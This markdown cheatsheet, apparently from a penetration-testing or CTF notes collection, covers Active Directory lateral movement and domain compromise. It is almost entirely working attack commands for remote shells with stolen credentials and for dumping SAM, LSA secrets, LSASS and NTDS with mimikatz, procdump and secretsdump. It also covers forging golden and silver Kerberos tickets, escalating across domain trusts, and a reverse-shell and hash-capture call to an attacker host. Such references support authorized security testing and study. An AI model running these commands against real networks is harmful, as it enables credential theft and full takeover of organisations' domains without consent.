# Lateral movement, credential dumping, tickets, trusts

> **What is going on.** With admin rights on a host, "remote execution" is nothing magic: the tools create a service, a scheduled task or a WMI process over SMB/RPC using your credential. "Dumping" is reading the places where Windows keeps secrets (SAM, LSA, LSASS memory, the DC's database). A forged ticket works because whoever knows the key that encrypts a ticket can write one. Background: [00-concepts.md §5](00-concepts.md#5-where-secrets-live-on-windows), [§6](00-concepts.md#6-crack-pass-relay-forge--what-a-secret-lets-you-do).

Variables: see [00-methodology.md](00-methodology.md). Every impacket tool takes `DOMAIN/user:pass@host`, or `-hashes :NTHASH`, or `-k -no-pass` with `KRB5CCNAME`.

## 1. Get a shell with a credential

| Method | Needs | Runs as | Notes |
|---|---|---|---|
| `evil-winrm -i $T -u $U -p "$P"` (or `-H $H`) | 5985/5986, *Remote Management Users* or admin | the user | best shell; `upload`/`download`, `menu` |
| `psexec.py $DOM/$U:"$P"@$T` | 445, local admin, writable `ADMIN$` | SYSTEM | drops a service binary (AV catches it) |
| `smbexec.py …` | 445, local admin | SYSTEM | no binary, one service per command |
| `wmiexec.py …` | 135 + dynamic RPC, local admin | the user | quiet, semi-interactive |
| `atexec.py … 'cmd'` | 445, local admin | SYSTEM | one command via scheduled task |
| `dcomexec.py …` | 135, local admin | the user | when the others are blocked |
| `xfreerdp3 /v:$T /u:$U /p:"$P" /d:$DOM /cert:ignore /dynamic-resolution +clipboard /drive:x,$PWD` | 3389, *Remote Desktop Users* | the user | pass-the-hash: `/pth:$H` (needs Restricted Admin mode) |
| `mssqlclient.py $DOM/$U:"$P"@$T -windows-auth` | 1433 | SQL service acct | `enable_xp_cmdshell` → `xp_cmdshell whoami` |
| `nxc smb $T -u $U -p "$P" -x 'whoami'` (`-X` PowerShell) | local admin | SYSTEM/user | add `--exec-method smbexec|wmiexec|atexec` |
| `ssh $U@$DOM@$T` | 22 (OpenSSH on Windows) | the user | |

Local (non-domain) account: `nxc smb $T -u administrator -H $H --local-auth`, `psexec.py ./administrator@$T -hashes :$H`.
Local admin but "access denied" over the network with a non-RID-500 local account → UAC remote restrictions (`LocalAccountTokenFilterPolicy`); domain accounts and the built-in Administrator are not affected.

```powershell
# from a Windows foothold
Enter-PSSession -ComputerName T -Credential (Get-Credential)
Invoke-Command -ComputerName T -ScriptBlock { whoami } -Credential $cred
$cred = New-Object PSCredential('CORP\u', (ConvertTo-SecureString 'P' -AsPlainText -Force))
runas /netonly /user:CORP\u powershell          # network-only logon: use other creds without a session
.\RunasCs.exe u P "cmd /c whoami" -d corp -l 8  # runas without a GUI; -r ATT:443 for a reverse shell
```

Kerberos double hop (WinRM session cannot reach a third host): use `runas /netonly`, RunasCs logon type 8/9, or pass creds explicitly inside the session.

## 2. Dump credentials remotely (local admin on the target)

```bash
secretsdump.py $DOM/$U:"$P"@$T                       # SAM + LSA secrets + cached domain logons (DCC2)
nxc smb $T -u $U -p "$P" --sam --lsa --dpapi
nxc smb $T -u $U -p "$P" -M lsassy                   # LSASS → logged-on users' hashes/tickets
nxc smb $T -u $U -p "$P" -M nanodump
nxc smb $DC -u $U -p "$P" --ntds                     # DCSync (needs replication rights)
secretsdump.py $DOM/$U:"$P"@$DC -just-dc             # all hashes + Kerberos keys
secretsdump.py $DOM/$U:"$P"@$DC -just-dc-user krbtgt
donpapi collect -d $DOM -u $U -p "$P" -t $T          # DPAPI: browsers, credential manager, wifi, certs
```

What each store gives you: **SAM** = local account NT hashes (reuse on other hosts) · **LSA secrets** = service-account
cleartext passwords, machine account hash, DPAPI keys · **DCC2** = slow hashes of the last domain logons (crack, cannot pass) ·
**LSASS** = hashes / tickets / sometimes cleartext of everyone logged on · **NTDS** = every domain hash.

## 3. Dump on the box

```powershell
reg save HKLM\SAM sam;  reg save HKLM\SYSTEM system;  reg save HKLM\SECURITY security
#   → secretsdump.py -sam sam -system system -security security LOCAL
tasklist /fi "imagename eq lsass.exe"
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump <PID> C:\Windows\Temp\l.dmp full
.\procdump.exe -accepteula -ma lsass.exe l.dmp
#   → pypykatz lsa minidump l.dmp
.\mimikatz.exe "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::sam" "lsadump::secrets" "lsadump::cache" "exit"
.\mimikatz.exe "lsadump::dcsync /domain:corp.local /user:krbtgt" "exit"
.\mimikatz.exe "sekurlsa::tickets /export" "exit";  .\Rubeus.exe dump /nowrap
# ntds.dit on a DC without DCSync rights (Backup Operators / local admin):
ntdsutil "ac i ntds" "ifm" "create full C:\Windows\Temp\ifm" q q
vssadmin create shadow /for=C:   # then copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopyN\Windows\NTDS\ntds.dit + SYSTEM hive
#   → secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```

**Passwords lying around** (run before fancy attacks):

```powershell
cmdkey /list                                              # saved creds → runas /savecred /user:X cmd
Get-ChildItem C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt | % { Get-Content $_ }
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"      # AutoAdminLogon / DefaultPassword
reg query HKLM /f password /t REG_SZ /s;  reg query HKCU /f password /t REG_SZ /s
findstr /spin "password" C:\*.xml C:\*.ini C:\*.config C:\*.txt 2>nul
dir /s /b C:\unattend.xml C:\Windows\Panther\Unattend* C:\Windows\sysprep\* C:\inetpub\wwwroot\web.config 2>nul
Get-ChildItem -Recurse -Include *.kdbx,*.ppk,id_rsa,*.pfx,*.vnc,*.rdg,*.config C:\Users 2>$null
```

More Windows-host looting and privilege escalation: [Machines/04-windows-privesc.md](../../Machines/01-cheatsheets/04-windows-privesc.md).

## 4. Pass-the-hash / ticket / key — which one

| You hold | Use |
|---|---|
| NT hash | `-hashes :$H` / `nxc -H` / `evil-winrm -H` — NTLM auth. Blocked for *Protected Users* and when NTLM is disabled → convert to a TGT: `getTGT.py -hashes :$H` (needs RC4 allowed) |
| AES256 key (from secretsdump `-just-dc`) | `getTGT.py -aesKey …` → works where RC4 is disabled |
| `.ccache` / `.kirbi` | `export KRB5CCNAME=…`, `-k -no-pass`, target by FQDN |
| Cleartext | everything, plus RDP |
| Machine account hash (`HOST$`) | LDAP enumeration, silver tickets for that host, S4U2self to impersonate an admin **on that host**: `getST.py -self -impersonate Administrator -altservice cifs/host.$DOM -k -no-pass $DOM/'HOST$'` |
| DCC2 | crack only (hashcat 2100) |
| NetNTLMv1/v2 | crack (5500/5600) or relay live; cannot be passed |

## 5. Forged tickets

```bash
lookupsid.py $DOM/$U:"$P"@$DC 0 | grep 'Domain SID'            # S-1-5-21-…
# Golden (krbtgt key → any user, any service, 10 years)
ticketer.py -nthash <krbtgt NT> -domain-sid <SID> -domain $DOM administrator       # prefer -aesKey <krbtgt aes256>
# Silver (service account / machine key → that service only, never touches the DC)
ticketer.py -nthash <svc or HOST$ NT> -domain-sid <SID> -domain $DOM -spn cifs/host.$DOM administrator
export KRB5CCNAME=$PWD/administrator.ccache;  psexec.py -k -no-pass $DOM/administrator@host.$DOM
```

Silver-ticket SPN by goal: `cifs` (files/psexec) · `host` (schtasks, services) · `http` (WinRM, with `wsman`) · `ldap` on a DC (DCSync) · `mssqlsvc` (log in to SQL as any user, e.g. a sysadmin).
Patched DCs (2021+) validate the PAC more strictly: use an existing username and the right RID, or use diamond/sapphire tickets (`ticketer.py -request …`).

## 6. Service-specific escalations inside the domain

- **MSSQL**: `enum_impersonate` → `exec_as_login sa` · `enum_links` → `use_link SRV2` → `xp_cmdshell` on the linked server · service account usually has `SeImpersonatePrivilege` → potato → SYSTEM · `xp_dirtree \\ATT\x` → NetNTLM of the service account → crack or relay · silver ticket for `MSSQLSvc/host:1433` with the service account hash.
- **WSUS / SCCM / Exchange / ADFS / Veeam / vCenter** on the network → each is a known path to DA; search `<product> active directory privilege escalation`.
- **GPO**: write on a GPO → `pyGPOAbuse.py $DOM/$U:"$P" -gpo-id <GUID> -command 'net localgroup administrators u /add' -f` → wait or `gpupdate /force`.
- **LAPS**: read the password → local admin on that host → dump → repeat.

## 7. Trusts (child → parent, or across forests)

```bash
nxc ldap $DC -u $U -p "$P" -M enum_trusts;   nltest /domain_trusts /all_trusts      # (second one on Windows)
# Child DA → Enterprise Admin: golden ticket with the parent's Enterprise Admins SID in SID history
lookupsid.py $DOM/$U:"$P"@<parent DC> 0 | grep 'Domain SID'
ticketer.py -nthash <child krbtgt NT> -domain-sid <child SID> -domain child.$DOM -extra-sid <parent SID>-519 administrator
export KRB5CCNAME=$PWD/administrator.ccache;  secretsdump.py -k -no-pass child.$DOM/administrator@parentdc.$DOM -just-dc
raiseChild.py -target-exec <parent DC> child.$DOM/administrator:"$P"               # automates the above
```

- Same idea with the **trust key** (`secretsdump … -just-dc-user 'PARENT$'`) → inter-realm TGT (`ticketer.py -spn krbtgt/PARENT …`).
- Cross-**forest** trusts filter SIDs (RID < 1000 dropped): look instead for foreign group members, shared passwords, unconstrained delegation + coercion across the trust, ADCS shared between forests, Kerberoastable accounts in the other forest (`GetUserSPNs.py -target-domain`).

## 8. Reaching the next network

Pivoting (chisel, ligolo-ng, SSH, proxychains) and file transfer: [Machines/05-pivoting.md](../../Machines/01-cheatsheets/05-pivoting.md) · [Machines/02-shells-and-transfers.md](../../Machines/01-cheatsheets/02-shells-and-transfers.md).
Through a SOCKS proxy: `proxychains -q nxc smb …` works; Kerberos through SOCKS needs TCP (`proxychains` handles it) and names in `/etc/hosts`; nmap needs `-sT -Pn`.
